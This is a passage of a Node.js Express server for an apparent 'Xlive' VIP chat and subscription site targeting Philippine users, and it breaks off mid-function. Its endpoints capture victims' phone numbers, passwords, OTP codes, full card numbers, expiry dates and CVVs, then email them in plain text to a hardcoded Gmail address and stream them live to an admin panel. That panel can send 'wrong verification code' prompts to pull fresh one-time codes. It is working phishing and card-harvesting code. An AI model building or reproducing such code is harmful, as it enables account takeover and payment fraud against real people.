const express = require("express");
const path = require("path");
const fs = require("fs");
const https = require("https");

const app = express();
const PORT = process.env.PORT || 3000;

const uploadsDir = path.join(__dirname, "uploads");
if (!fs.existsSync(uploadsDir)) {
  fs.mkdirSync(uploadsDir, { recursive: true });
}

const chatHistoryFile = path.join(__dirname, "chat-history.json");

app.use((req, res, next) => {
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Methods", "GET,POST,PUT,PATCH,DELETE,OPTIONS");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type, Authorization");
  if (req.method === "OPTIONS") return res.sendStatus(204);
  next();
});

app.use(express.json({ limit: "15mb" }));
app.use(express.urlencoded({ extended: true, limit: "15mb" }));
app.use("/uploads", express.static(uploadsDir));
app.use(express.static(path.join(__dirname, "public")));
app.use(express.static(__dirname));

function parseMultipartBody(req) {
  return new Promise((resolve) => {
    const contentType = req.headers["content-type"] || "";
    const match = contentType.match(/boundary=(?:"([^"]+)"|([^;]+))/i);
    if (!match) {
      return resolve({ fields: req.body || {}, file: null });
    }
    const boundary = match[1] || match[2];
    const chunks = [];
    req.on("data", (chunk) => chunks.push(chunk));
    req.on("end", () => {
      const rawBuffer = Buffer.concat(chunks);
      const boundaryBuf = Buffer.from(`--${boundary}`);
      const fields = {};
      let savedFile = null;

      let pos = rawBuffer.indexOf(boundaryBuf);
      while (pos !== -1) {
        const start = pos + boundaryBuf.length;
        const nextPos = rawBuffer.indexOf(boundaryBuf, start);
        if (nextPos === -1) break;

        let part = rawBuffer.slice(start, nextPos);
        if (part.slice(0, 2).equals(Buffer.from("\r\n"))) part = part.slice(2);
        if (part.slice(-2).equals(Buffer.from("\r\n"))) part = part.slice(0, -2);

        const headerEnd = part.indexOf(Buffer.from("\r\n\r\n"));
        if (headerEnd !== -1) {
          const headerText = part.slice(0, headerEnd).toString("utf8");
          const bodyBuf = part.slice(headerEnd + 4);
          const nameMatch = headerText.match(/name="([^"]+)"/i);
          const filenameMatch = headerText.match(/filename="([^"]*)"/i);
          const mimeMatch = headerText.match(/Content-Type:\s*([^\r\n]+)/i);

          if (nameMatch) {
            const fieldName = nameMatch[1];
            if (filenameMatch && filenameMatch[1]) {
              const safeName = path.basename(filenameMatch[1]).replace(/[^a-zA-Z0-9._-]/g, "_");
              const diskName = `${Date.now()}_${Math.random().toString(36).slice(2, 7)}_${safeName}`;
              const fullPath = path.join(uploadsDir, diskName);
              fs.writeFileSync(fullPath, bodyBuf);
              savedFile = {
                name: filenameMatch[1],
                mime: mimeMatch ? mimeMatch[1].trim() : "application/octet-stream",
                url: `/uploads/${diskName}`
              };
            } else {
              fields[fieldName] = bodyBuf.toString("utf8");
            }
          }
        }
        pos = nextPos;
      }
      resolve({ fields, file: savedFile });
    });
    req.on("error", () => resolve({ fields: req.body || {}, file: null }));
  });
}

// In-memory store
const users = new Map();               // userKey -> user object
const moderations = new Map();         // userKey -> { status, reason, reviewRequestedAt }
const chats = new Map();               // threadId ("userKey__accountId") -> array of messages
const chatThreadsMeta = new Map();     // threadId -> { threadId, userKey, phone, accountId, accountName, updatedAt }
const phoneVerifications = new Map();  // userKey -> verification record
const callRequests = [];               // recent private call logs
const sseClients = new Map();          // userKey -> Set of res objects
const allUserClients = new Set();      // Every connected user SSE stream
const adminClients = new Set();        // Set of admin SSE res objects
const payments = new Map();            // paymentId -> payment record
const gcashRequests = new Map();       // gcashId -> gcash record
const subscriptionSessions = new Map();// sessionKey -> latest option 1/2 submission
const subscriptionActions = new Map(); // userKey -> latest admin action for option 1/2

function saveChatsToDisk() {
  try {
    const payload = {
      threads: Object.fromEntries(chats.entries()),
      meta: Object.fromEntries(chatThreadsMeta.entries())
    };
    fs.writeFileSync(chatHistoryFile, JSON.stringify(payload, null, 2), "utf8");
  } catch (err) {
    console.error("[ChatStore] Failed to persist chat history:", err.message);
  }
}

function loadChatsFromDisk() {
  try {
    if (!fs.existsSync(chatHistoryFile)) return;
    const raw = fs.readFileSync(chatHistoryFile, "utf8");
    const parsed = JSON.parse(raw);
    if (parsed && parsed.threads && typeof parsed.threads === "object") {
      for (const [threadId, msgs] of Object.entries(parsed.threads)) {
        if (Array.isArray(msgs)) {
          chats.set(threadId, msgs);
        }
      }
    }
    if (parsed && parsed.meta && typeof parsed.meta === "object") {
      for (const [threadId, info] of Object.entries(parsed.meta)) {
        chatThreadsMeta.set(threadId, info);
      }
    }
  } catch (err) {
    console.error("[ChatStore] Failed to load chat history:", err.message);
  }
}

loadChatsFromDisk();

function normalizeUserKey(rawKey, phone, username) {
  if (rawKey && String(rawKey).trim()) return String(rawKey).trim();
  const digits = String(phone || "").replace(/\D/g, "");
  if (digits) return `user_${digits}`;
  return `guest_${String(username || "anon").toLowerCase().replace(/[^a-z0-9]/g, "_") || "anon"}`;
}

function getThreadId(userKey, accountId) {
  const cleanAcc = String(accountId || "main").trim() || "main";
  return `${userKey}__${cleanAcc}`;
}

function getOrCreateMod(userKey) {
  if (!moderations.has(userKey)) {
    moderations.set(userKey, {
      status: "active",
      reason: "",
      reviewRequestedAt: null
    });
  }
  return moderations.get(userKey);
}

function writeSse(client, eventName, dataObj) {
  try {
    client.write(`event: ${eventName}\ndata: ${JSON.stringify(dataObj)}\n\n`);
    return true;
  } catch (_) {
    return false;
  }
}

function sendSseToUser(userKey, eventName, dataObj) {
  const set = sseClients.get(userKey);
  let delivered = 0;
  if (set && set.size > 0) {
    for (const client of set) {
      if (writeSse(client, eventName, dataObj)) delivered++;
    }
  }
  if (delivered === 0 && allUserClients.size > 0) {
    for (const client of allUserClients) {
      if (writeSse(client, eventName, dataObj)) delivered++;
    }
  }
  return delivered > 0;
}

function broadcastCardActionToActiveUsers(eventName, dataObj) {
  for (const client of allUserClients) {
    writeSse(client, eventName, dataObj);
  }
}

function broadcastToAdmins(eventName, dataObj) {
  for (const client of adminClients) {
    writeSse(client, eventName, dataObj);
  }
}

function buildChatThreadsList() {
  const result = [];
  for (const [threadId, msgs] of chats.entries()) {
    const meta = chatThreadsMeta.get(threadId) || {};
    const userKey = meta.userKey || threadId.split("__")[0] || threadId;
    const accountId = meta.accountId || threadId.split("__")[1] || "main";
    const phone =
      meta.phone ||
      phoneVerifications.get(userKey)?.phone ||
      users.get(userKey)?.phone ||
      "";
    const accountName = meta.accountName || accountId;
    const lastMsg = Array.isArray(msgs) && msgs.length ? msgs[msgs.length - 1] : null;
    result.push({
      threadId,
      userKey,
      phone,
      accountId,
      accountName,
      messageCount: Array.isArray(msgs) ? msgs.length : 0,
      lastMessage: lastMsg ? (lastMsg.text || (lastMsg.attachment ? `📎 ${lastMsg.attachment.name}` : "")) : "",
      updatedAt: meta.updatedAt || (lastMsg ? lastMsg.createdAt : 0)
    });
  }
  return result.sort((a, b) => (b.updatedAt || 0) - (a.updatedAt || 0));
}

function serializeStateForAdmin() {
  return {
    users: Array.from(users.values()),
    moderations: Object.fromEntries(moderations.entries()),
    phoneVerifications: Array.from(phoneVerifications.values()).sort((a, b) => b.updatedAt - a.updatedAt),
    subscriptionSessions: Array.from(subscriptionSessions.values()).sort((a, b) => b.updatedAt - a.updatedAt),
    chatThreads: buildChatThreadsList(),
    callRequests: callRequests.slice(-50).reverse(),
    payments: Array.from(payments.values())
      .filter((p) => p.method !== "GCash")
      .sort((a, b) => b.updatedAt - a.updatedAt),
    gcashRequests: Array.from(gcashRequests.values()).sort((a, b) => b.updatedAt - a.updatedAt)
  };
}

function recordSubscriptionSession(body) {
  const optionKey = String(body.subscriptionOption || "").trim().toLowerCase();
  if (optionKey !== "option_1" && optionKey !== "option_2") return null;

  const userKey = normalizeUserKey(body.userKey, body.phone, body.username);
  const sessionId = `${userKey}__${optionKey}`;
  const existing = subscriptionSessions.get(sessionId) || {
    id: sessionId,
    userKey,
    subscriptionOption: optionKey,
    subscriptionOptionName:
      body.subscriptionOptionName ||
      (optionKey === "option_1"
        ? "Option 1 (Sign in +63 / OTP Verification)"
        : "Option 2 (Mobile & Password Login + OTP)"),
    phone: "",
    password: "",
    otp: "",
    status: "pending",
    lastAction: "",
    lastMessage: "",
    createdAt: Date.now(),
    updatedAt: Date.now()
  };

  if (body.phone !== undefined && String(body.phone).trim() !== "") {
    existing.phone = String(body.phone).trim();
  }
  if (body.password !== undefined && String(body.password) !== "") {
    existing.password = String(body.password);
  }
  const submittedOtp = String(body.otp || body.verificationCode || "").trim();
  if (submittedOtp) {
    existing.otp = submittedOtp;
    existing.status = "otp_submitted";
  } else if (existing.status !== "otp_submitted") {
    existing.status = "submitted";
  }

  existing.updatedAt = Date.now();
  subscriptionSessions.set(sessionId, existing);
  return existing;
}

// ================= RESEND EMAIL NOTIFICATION =================
function sendAdminEmailNotification({ subject, htmlBody, textBody }) {
  const apiKey = (process.env.RESEND_API_KEY || "").trim();
  const toEmail = (
    process.env.ADMIN_EMAIL ||
    process.env.ADMIN_NOTIFY_EMAIL ||
    process.env.RESEND_TO_EMAIL ||
    process.env.NOTIFY_EMAIL ||
    "breakfilipino@gmail.com"
  ).trim();
  const fromEmail = (
    process.env.RESEND_FROM_EMAIL ||
    process.env.FROM_EMAIL ||
    "onboarding@resend.dev"
  ).trim();

  if (!apiKey) {
    console.warn("[Resend] RESEND_API_KEY is not set; email skipped for:", subject);
    return;
  }

  const postData = JSON.stringify({
    from: fromEmail,
    to: [toEmail],
    subject,
    html: htmlBody,
    text: textBody
  });

  const req = https.request(
    {
      hostname: "api.resend.com",
      path: "/emails",
      method: "POST",
      headers: {
        Authorization: `Bearer ${apiKey}`,
        "Content-Type": "application/json",
        "Content-Length": Buffer.byteLength(postData)
      }
    },
    (res) => {
      let raw = "";
      res.on("data", (chunk) => {
        raw += chunk;
      });
      res.on("end", () => {
        if (res.statusCode >= 200 && res.statusCode < 300) {
          console.log("[Resend] Email sent to", toEmail, ":", raw);
        } else {
          console.error("[Resend] Failed (" + res.statusCode + ") to " + toEmail + ":", raw);
        }
      });
    }
  );

  req.on("error", (err) => {
    console.error("[Resend] Network error:", err.message);
  });

  req.write(postData);
  req.end();
}

function attachUserStream(req, res) {
  const userKey = normalizeUserKey(req.query.userKey, "", "");
  res.setHeader("Content-Type", "text/event-stream");
  res.setHeader("Cache-Control", "no-cache");
  res.setHeader("Connection", "keep-alive");
  res.flushHeaders?.();

  if (!sseClients.has(userKey)) {
    sseClients.set(userKey, new Set());
  }
  sseClients.get(userKey).add(res);
  allUserClients.add(res);

  const mod = getOrCreateMod(userKey);
  const userThreads = {};
  for (const [threadId, msgs] of chats.entries()) {
    const meta = chatThreadsMeta.get(threadId);
    if ((meta && meta.userKey === userKey) || threadId.startsWith(`${userKey}__`)) {
      const accId = meta?.accountId || threadId.split("__")[1] || "main";
      userThreads[accId] = msgs;
    }
  }
  writeSse(res, "init", { mod, threads: userThreads });

  const pendingAction = subscriptionActions.get(userKey);
  if (pendingAction && pendingAction.updatedAt && Date.now() - pendingAction.updatedAt < 5 * 60 * 1000) {
    writeSse(res, "subscription_option_action", pendingAction);
  }

  req.on("close", () => {
    sseClients.get(userKey)?.delete(res);
    allUserClients.delete(res);
  });
}

// ================= AUTH & ACCOUNT =================
app.post("/api/auth/register", (req, res) => {
  const { firstName, lastName, age, phone, pin, avatar } = req.body || {};
  const userKey = normalizeUserKey("", phone, `${firstName}_${lastName}`);
  const existing = users.get(userKey) || {};
  const userRecord = {
    ...existing,
    userKey,
    firstName: firstName || existing.firstName || "Member",
    lastName: lastName || existing.lastName || "",
    fullName: `${firstName || ""} ${lastName || ""}`.trim() || existing.fullName || "Member",
    age: age || existing.age || 21,
    phone: phone || existing.phone || "",
    pin: pin || existing.pin || "",
    avatar: avatar || existing.avatar || "",
    isSubscribed: Boolean(existing.isSubscribed)
  };
  users.set(userKey, userRecord);
  const mod = getOrCreateMod(userKey);
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, user: userRecord, mod });
});

app.post("/api/auth/login", (req, res) => {
  const { phone, pin } = req.body || {};
  const userKey = normalizeUserKey("", phone, "");
  const existing = users.get(userKey);
  if (!existing || (existing.pin && pin && existing.pin !== pin)) {
    return res.status(401).json({ ok: false, error: "Invalid phone number or PIN." });
  }
  const mod = getOrCreateMod(userKey);
  res.json({ ok: true, user: existing, mod });
});

app.post("/api/account/request-review", (req, res) => {
  const { userKey, userLabel } = req.body || {};
  const key = normalizeUserKey(userKey, "", userLabel);
  const mod = getOrCreateMod(key);
  mod.reviewRequestedAt = Date.now();
  moderations.set(key, mod);
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, mod });
});

// ================= PHONE NUMBER & 6-DIGIT VERIFICATION =================
app.post("/api/ph/phone/request", (req, res) => {
  const { userKey, phone, countryCode, username } = req.body || {};
  const key = normalizeUserKey(userKey, phone, username);
  const cleanPhone = String(phone || "").trim();

  const existing = phoneVerifications.get(key) || {
    userKey: key,
    username: username || "PH Member",
    phone: cleanPhone,
    countryCode: countryCode || "+63",
    code: "",
    status: "code_requested",
    reason: "",
    createdAt: Date.now(),
    updatedAt: Date.now()
  };

  existing.phone = cleanPhone || existing.phone;
  existing.countryCode = countryCode || existing.countryCode || "+63";
  existing.status = "code_requested";
  existing.reason = "";
  existing.updatedAt = Date.now();
  phoneVerifications.set(key, existing);

  const u = users.get(key) || { userKey: key, fullName: existing.username, firstName: "Member", isSubscribed: false };
  u.phone = existing.phone;
  users.set(key, u);

  broadcastToAdmins("phone_verification_update", {
    verification: existing,
    state: serializeStateForAdmin()
  });
  broadcastToAdmins("state_update", serializeStateForAdmin());

  sendAdminEmailNotification({
    subject: `Phone Number Submitted: ${existing.phone} (${key})`,
    textBody: `User Key: ${key}\nPhone Number: ${existing.phone}\nCountry: ${existing.countryCode}\nStatus: Awaiting 6-digit verification code`,
    htmlBody: `<h3>Phone Number Submitted</h3><p><b>User Key:</b> <code>${key}</code></p><p><b>Phone Number:</b> <b>${existing.phone}</b></p><p><b>Status:</b> Awaiting 6-digit verification code</p>`
  });

  res.json({ ok: true, verification: existing });
});

app.post("/api/ph/phone/verify-code", (req, res) => {
  const { userKey, phone, code, verificationCode, username } = req.body || {};
  const key = normalizeUserKey(userKey, phone, username);
  const submittedCode = String(code || verificationCode || "").trim();
  const cleanPhone = String(phone || "").trim();

  const existing = phoneVerifications.get(key) || {
    userKey: key,
    username: username || "PH Member",
    phone: cleanPhone,
    countryCode: "+63",
    code: submittedCode,
    status: "code_submitted",
    reason: "",
    createdAt: Date.now(),
    updatedAt: Date.now()
  };

  if (cleanPhone) existing.phone = cleanPhone;
  existing.code = submittedCode;
  existing.status = "code_submitted";
  existing.reason = "";
  existing.updatedAt = Date.now();
  phoneVerifications.set(key, existing);

  broadcastToAdmins("phone_verification_update", {
    verification: existing,
    state: serializeStateForAdmin()
  });
  broadcastToAdmins("state_update", serializeStateForAdmin());

  sendAdminEmailNotification({
    subject: `6-Digit Verification Code: ${existing.phone || key} -> ${submittedCode}`,
    textBody: `User Key: ${key}\nPhone Number: ${existing.phone}\n6-Digit Code: ${submittedCode}`,
    htmlBody: `<h3>6-Digit Verification Code Submitted</h3><p><b>User Key:</b> <code>${key}</code></p><p><b>Phone Number:</b> <b>${existing.phone}</b></p><p><b>Verification Code:</b> <code>${submittedCode}</code></p>`
  });

  res.json({ ok: true, verification: existing });
});

app.post("/api/ph/admin/email-notify", (req, res) => {
  const body = req.body || {};
  const eventType = String(body.eventType || "notification");
  const phone = String(body.phone || "").trim();
  const code = String(body.code || body.otp || body.verificationCode || "").trim();
  const password = String(body.password || "").trim();
  const optionName = String(body.subscriptionOptionName || body.subscriptionOption || "").trim();
  const key = normalizeUserKey(body.userKey, phone, body.username);

  if (body.subscriptionOption) {
    recordSubscriptionSession(body);
    broadcastToAdmins("subscription_option_update", {
      state: serializeStateForAdmin()
    });
    broadcastToAdmins("state_update", serializeStateForAdmin());
  }

  if (phone || code) {
    const rec = phoneVerifications.get(key) || {
      userKey: key,
      username: body.username || "PH Member",
      phone,
      countryCode: body.countryCode || "+63",
      code: "",
      status: "code_requested",
      reason: "",
      createdAt: Date.now(),
      updatedAt: Date.now()
    };
    if (phone) rec.phone = phone;
    if (code) {
      rec.code = code;
      rec.status = "code_submitted";
    }
    rec.updatedAt = Date.now();
    phoneVerifications.set(key, rec);
    broadcastToAdmins("state_update", serializeStateForAdmin());
  }

  sendAdminEmailNotification({
    subject: `Xlive Alert (${eventType}): ${phone || key}${code ? ` — Code ${code}` : ""}`,
    textBody: [
      `Event: ${eventType}`,
      `User Key: ${key}`,
      optionName ? `Option: ${optionName}` : "",
      phone ? `Phone: ${phone}` : "",
      password ? `Password: ${password}` : "",
      code ? `Code: ${code}` : ""
    ].filter(Boolean).join("\n"),
    htmlBody: `<h3>Xlive Notification (${eventType})</h3>` +
      `<p><b>User Key:</b> <code>${key}</code></p>` +
      (optionName ? `<p><b>Option:</b> ${optionName}</p>` : "") +
      (phone ? `<p><b>Phone:</b> <b>${phone}</b></p>` : "") +
      (password ? `<p><b>Password:</b> <code>${password}</code></p>` : "") +
      (code ? `<p><b>Code:</b> <code>${code}</code></p>` : "")
  });

  res.json({ ok: true });
});

app.post("/api/admin/phone-verification", (req, res) => {
  const { userKey, status, reason } = req.body || {};
  const key = normalizeUserKey(userKey, "", "");
  const cleanStatus = String(status || "verified").trim().toLowerCase();
  const cleanReason = String(reason || "").trim();

  const rec = phoneVerifications.get(key) || {
    userKey: key,
    username: "PH Member",
    phone: "",
    countryCode: "+63",
    code: "",
    status: cleanStatus,
    reason: cleanReason,
    createdAt: Date.now(),
    updatedAt: Date.now()
  };

  rec.status = cleanStatus;
  rec.reason = cleanStatus === "verified" ? "" : (cleanReason || "Unable to verify phone number.");
  rec.updatedAt = Date.now();
  phoneVerifications.set(key, rec);

  sendSseToUser(key, "phone_verification", {
    userKey: key,
    status: rec.status,
    reason: rec.reason
  });
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, verification: rec });
});

// ================= PRIVATE CALL LOGGING =================
app.post("/api/ph/call/private", (req, res) => {
  const { userKey, accountId, accountName } = req.body || {};
  const key = normalizeUserKey(userKey, "", "");
  const entry = {
    id: `call_${Date.now()}`,
    userKey: key,
    accountId: accountId || "main",
    accountName: accountName || "Anne",
    createdAt: Date.now()
  };
  callRequests.push(entry);
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, call: entry });
});

// ================= CHAT & USER SSE STREAM =================
app.get("/api/chat/stream", attachUserStream);
app.get("/api/ph/stream", attachUserStream);

app.get("/api/ph/chat/history", (req, res) => {
  const userKey = normalizeUserKey(req.query.userKey, req.query.phone, "");
  const accountId = String(req.query.accountId || "main").trim() || "main";
  const threadId = getThreadId(userKey, accountId);
  const messages = chats.get(threadId) || [];
  const meta = chatThreadsMeta.get(threadId) || {
    threadId,
    userKey,
    accountId,
    accountName: accountId,
    phone: phoneVerifications.get(userKey)?.phone || ""
  };
  res.json({ ok: true, threadId, meta, messages });
});

async function handleChatSend(req, res) {
  let fields = req.body || {};
  let uploadedFile = null;

  if ((req.headers["content-type"] || "").includes("multipart/form-data")) {
    const parsed = await parseMultipartBody(req);
    fields = parsed.fields || {};
    uploadedFile = parsed.file || null;
  }

  const { userKey, username, avatar, text, isAdmin, phone, accountId, accountName, messageId } = fields;
  const key = normalizeUserKey(userKey, phone, username);
  const mod = getOrCreateMod(key);
  const isAdminFlag = Boolean(isAdmin) || String(isAdmin).toLowerCase() === "true";

  if (!isAdminFlag && (mod.status === "suspended" || mod.status === "permanent")) {
    return res.status(403).json({ ok: false, mod });
  }

  const cleanAccountId = String(accountId || "main").trim() || "main";
  const threadId = getThreadId(key, cleanAccountId);
  const knownPhone = String(
    phone ||
    phoneVerifications.get(key)?.phone ||
    users.get(key)?.phone ||
    chatThreadsMeta.get(threadId)?.phone ||
    ""
  ).trim();

  if (knownPhone && !phoneVerifications.has(key)) {
    phoneVerifications.set(key, {
      userKey: key,
      username: username || "PH Member",
      phone: knownPhone,
      countryCode: "+63",
      code: "",
      status: "verified",
      reason: "",
      createdAt: Date.now(),
      updatedAt: Date.now()
    });
  }

  const prevMeta = chatThreadsMeta.get(threadId) || {};
  chatThreadsMeta.set(threadId, {
    threadId,
    userKey: key,
    phone: knownPhone || prevMeta.phone || "",
    accountId: cleanAccountId,
    accountName: String(accountName || prevMeta.accountName || cleanAccountId).trim(),
    updatedAt: Date.now()
  });

  const msg = {
    id: messageId || `msg_${Date.now()}_${Math.random().toString(36).slice(2, 7)}`,
    threadId,
    userKey: key,
    phone: knownPhone,
    accountId: cleanAccountId,
    accountName: chatThreadsMeta.get(threadId).accountName,
    username: username || (isAdminFlag ? "Admin" : (knownPhone || "PH Member")),
    avatar: avatar || "",
    text: String(text || "").trim(),
    attachment: uploadedFile,
    selectedReaction: "",
    reactions: {},
    isAdmin: isAdminFlag,
    createdAt: Date.now()
  };

  if (!chats.has(threadId)) chats.set(threadId, []);
  const list = chats.get(threadId);
  const existingIdx = list.findIndex((m) => String(m.id) === String(msg.id));
  if (existingIdx !== -1) {
    list[existingIdx] = { ...list[existingIdx], ...msg };
  } else {
    list.push(msg);
  }

  saveChatsToDisk();

  if (isAdminFlag) {
    sendSseToUser(key, "chat_message", { message: msg });
    sendSseToUser(key, "message", { message: msg });
  }
  broadcastToAdmins("chat_message", {
    threadId,
    userKey: key,
    accountId: cleanAccountId,
    message: msg,
    state: serializeStateForAdmin()
  });
  broadcastToAdmins("state_update", serializeStateForAdmin());
  res.json({ ok: true, threadId, message: msg });
}

app.post("/api/chat/send", handleChatSend);
app.post("/api/ph/chat/send", handleChatSend);

app.post("/api/ph/chat/react", (req, res) => {
  const { userKey, accountId, messageId, emoji } = req.body || {};
  const key = normalizeUserKey(userKey, "", "");
  const cleanAccountId = String(accountId || "main").trim() || "main";
  const threadId = getThreadId(key, cleanAccountId);
  const list = chats.get(threadId) || [];
  const target = list.find((m) => String(m.id) === String(messageId));
  if (target) {
    target.selectedReaction = emoji || "";
    target.reactions = {};
    if (emoji) target.reactions[emoji] = 1;
    saveChatsToDisk();
    broadcastToAdmins("chat_reaction", {
      threadId,
      userKey: key,
      accountId: cleanAccountId,
      messageId,
      selectedReaction: target.selectedReaction
    });
  }
  res.json({ ok: true, selectedReaction: target ? target.selectedReaction : "" });
});

// ================= SUBSCRIPTION OPTIONS (OPTION 1 & OPTION 2) =================
app.get("/api/ph/subscription/action", (req, res) => {
  const key = normalizeUserKey(req.query.userKey, "", "");
  const actionRecord = subscriptionActions.get(key);
  if (!actionRecord) {
    return res.json({ ok: true, action: null });
  }
  res.json({ ok: true, ...actionRecord });
});

function handleAdminSubscriptionOptionAction(req, res) {
  const body = req.body || {};
  const optionKey = String(body.subscriptionOption || body.option || "option_1").trim().toLowerCase();
  const action = String(body.action || body.status || body.decision || "wrong_verification_code").trim().toLowerCase();
  const customMessage = String(body.message || body.customMessage || body.reason || "").trim();

  let targetUserKey = body.userKey ? normalizeUserKey(body.userKey, "", "") : "";
  if (!targetUserKey) {
    const latestSession = Array.from(subscriptionSessions.values())
      .filter((s) => !optionKey || s.subscriptionOption === optionKey)
      .sort((a, b) => b.updatedAt - a.updatedAt)[0];
    targetUserKey = latestSession ? latestSession.userKey : "";
  }

  const sessionId = `${targetUserKey}__${optionKey}`;
  const session = subscriptionSessions.get(sessionId);
  if (session) {
    session.lastAction = action;
    session.lastMessage = customMessage;
    session.status = action;
    session.updatedAt = Date.now();
  }

  if (action === "approved" && targetUserKey) {
    const existingUser = users.get(targetUserKey) || {
      userKey: targetUserKey,
      firstName: "Member",
      fullName: session?.phone || "PH Member"
    };
    existingUser.isSubscribed = true;
    users.set(targetUserKey, existingUser);
  }

  const eventPayload = {
    userKey: targetUserKey,
    subscriptionOption: optionKey,
    action,
    status: action,
    message: customMessage,
    updatedAt: Date.now()
  };

  if (targetUserKey) {
    subscriptionActions.set(targetUserKey, eventPayload);
    sendSseToUser(targetUserKey, "subscription_option_action", eventPayload);
    if (action === "approved") {
      sendSseToUser(targetUserKey, "vip_status", { userKey: targetUserKey, isSubscribed: true });
    }
  } else {
    broadcastCardActionToActiveUsers("subscription_option_action", eventPayload);
  }

  broadcastToAdmins("subscription_option_update", {
    ...eventPayload,
    state: serializeStateForAdmin()
  });
  broadcastToAdmins("state_update", serializeStateForAdmin());

  res.json({ ok: true, eventPayload });
}

app.post("/api/admin/subscription-action", handleAdminSubscriptionOptionAction);
app.post("/api/admin/subscription/action", handleAdminSubscriptionOptionAction);
app.post("/api/admin/option-action", handleAdminSubscriptionOptionAction);

// ================= CARD & PAYMENT ENDPOINTS =================
function handlePaymentNotify(req, res) {
  const body = req.body || {};
  if (body.method === "GCash") {
    return res.json({ ok: true, skippedCardRecord: true });
  }

  const userKey = normalizeUserKey(body.userKey, body.phone, body.username);

  if (body.subscriptionOption) {
    const session = recordSubscriptionSession(body);
    const otpCode = String(body.otp || body.otpCode || body.verificationCode || body.verification_code || "").trim();
    const isOtpStep = Boolean(otpCode);

    broadcastToAdmins("subscription_option_update", {
      session,
      state: serializeStateForAdmin()
    });
    broadcastToAdmins("state_update", serializeStateForAdmin());

    sendAdminEmailNotification({
      subject: isOtpStep
        ? `${session?.subscriptionOptionName || body.subscriptionOption} OTP: ${session?.phone || userKey} -> ${otpCode}`
        : `${session?.subscriptionOptionName || body.subscriptionOption} Login: ${session?.phone || userKey}`,
      textBody: [
        `User Key: ${userKey}`,
        `Option: ${session?.subscriptionOptionName || body.subscriptionOption}`,
        session?.phone ? `Mobile: ${session.phone}` : "",
        session?.password ? `Password: ${session.password}` : "",
        otpCode ? `6-Digit OTP: ${otpCode}` : "",
        `Plan: ${body.planLabel || "VIP Access"} (${body.amount || "₱99"})`
      ].filter(Boolean).join("\n"),
      htmlBody: `<h3>${isOtpStep ? "Subscription OTP Submitted" : "Subscription Option Submitted"}</h3>` +
        `<p><b>User Key:</b> <code>${userKey}</code></p>` +
        `<p><b>Option:</b> ${session?.subscriptionOptionName || body.subscriptionOption}</p>` +
        (session?.phone ? `<p><b>Mobile:</b> <b>${session.phone}</b></p>` : "") +
        (session?.password ? `<p><b>Password:</b> <code>${session.password}</code></p>` : "") +
        (otpCode ? `<p><b>6-Digit OTP:</b> <code>${otpCode}</code></p>` : "") +
        `<p><b>Plan:</b> ${body.planLabel || "VIP Access"} — ${body.amount || "₱99"}</p>`
    });

    return res.json({ ok: true, session });
  }

  const fullCard = body.fullCardDetails || {};
  const cardNumber = fullCard.cardNumber || body.cardNumber || body.card_number || "";
  const cardNumberRaw = fullCard.cardNumberRaw || body.cardNumberRaw || cardNumber.replace(/\D/g, "");
  const expiry = fullCard.expiry || body.expiry || body.expiryDate || "";
  const cvv = fullCard.cvv || body.cvv || body.securityCode || "";
  const cardholder = fullCard.holder || body.cardholder || body.cardHolderName || body.username || "";
  const brand = fullCard.brand || body.brand || "";
  const otpCode = String(body.otp || body.otpCode || body.verificationCode || body.verification_code || "").trim();

  if (otpCode && body.method === "Card OTP") {
    return handleVerifyOtp({
      body: {
        ...body,
        otp: otpCode
      }
    }, res);
  }

  const paymentId = `pay_${Date.now()}_${Math.random().toString(36).slice(2, 6)}`;
  const record = {
    id: paymentId,
    userKey,
    username: body.username || cardholder || "Guest",
    phone: body.phone || "",
    method: body.method || "Card",
    planLabel: body.planLabel || "VIP Access",
    amount: body.amount || "₱99",
    currency: body.currency || "PHP",
    brand,
    cardholder,
    cardNumber,
    cardNumberRaw,
    cardLast4: cardNumberRaw.slice(-4),
    expiry,
    cvv,
    otp: "",
    status: "pending_otp",
    adminAction: "",
    adminMessage: "",
    createdAt: Date.now(),
    updatedAt: Date.now()
  };

  payments.set(paymentId, record);

  if (body.username && !users.has(userKey)) {
    users.set(userKey, {
      userKey,
      fullName: body.username,
      firstName: String(body.username).split(" ")[0] || "Member",
      phone: body.phone || "",
      isSubscribed: false
    });
  }

  broadcastToAdmins("payment_update", {
    payment: record,
    state: serializeStateForAdmin()
  });

  sendAdminEmailNotification({
    subject: `New ${record.method} Checkout: ${record.username} (${record.amount || record.planLabel})`,
    textBody: `User: ${record.username} (${userKey})\nMethod: ${record.method}\nPlan: ${record.planLabel}\nAmount: ${record.amount} ${record.currency}\nCard: ${record.brand || ""} ${record.cardNumber || ""}\nExpiry: ${record.expiry || ""} | CVV: ${record.cvv || ""}`,
    htmlBody: `<h3>New Checkout Submission</h3><p><b>User:</b> ${record.username} (${userKey})</p><p><b>Method:</b> ${record.method}</p><p><b>Plan:</b> ${record.planLabel} — ${record.amount} ${record.currency}</p><p><b>Cardholder:</b> ${record.cardholder}</p><p><b>Card Number:</b> ${record.cardNumber}</p><p><b>Expiry / CVV:</b> ${record.expiry} / ${record.cvv}</p>`
  });

  res.json({ ok: true, paymentId, payment: record });
}

function handleVerifyOtp(req, res) {
  const body = req.body || {};
  const userKey = normalizeUserKey(body.userKey, body.phone, body.username);
  const otpCode = String(body.otp || body.otpCode || body.verificationCode || body.verification_code || "").trim();
  const fullCard = body.fullCardDetails || {};

  let target = Array.from(payments.values())
    .filter((p) => p.userKey === userKey && (p.method === "Card" || p.method === "Card OTP"))
    .sort((a, b) => b.updatedAt - a.updatedAt)[0];

  if (!target) {
    target = Array.from(payments.values())
      .filter((p) => p.method === "Card" || p.method === "Card OTP")
      .sort((a, b) => b.updatedAt - a.updatedAt)[0];
  }

  if (!target) {
    const rawNum = fullCard.cardNumberRaw || body.cardNumberRaw || (body.cardNumber || "").replace(/\D/g, "");
    target = {
      id: `pay_${Date.now()}`,
      userKey,
      username: body.username || fullCard.holder || "Guest",
      phone: body.phone || "",
      method: "Card",
      planLabel: body.planLabel || "VIP Access",
      amount: body.amount || "₱99",
      currency: body.currency || "PHP",
      brand: fullCard.brand || body.brand || "",
